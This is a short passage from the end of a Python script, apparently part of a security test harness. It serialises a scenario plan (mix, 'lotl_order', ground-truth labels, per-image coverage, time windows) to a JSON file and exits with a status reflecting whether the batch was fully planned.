            "mix": MIX, "lotl_order": LOTL_ORDER,
            "scenarios": {sid: {"name": n, "kind": k, "ground_truth": g, "family": f}
                          for sid, (n, k, g, f) in SCENARIOS.items()},
            "per_image": planned, "unplanned": missing, "coverage": coverage, "planned_windows": windows}
    PLAN_PATH.write_text(json.dumps(plan, indent=2) + "\n", encoding="utf-8")
    print(f"\nwrote {rel(PLAN_PATH)} and {rel(INVENTORY_PATH)}")
    return 0 if all(k in planned for k in BATCH14_ORDER) else 1


if __name__ == "__main__":
    raise SystemExit(main())
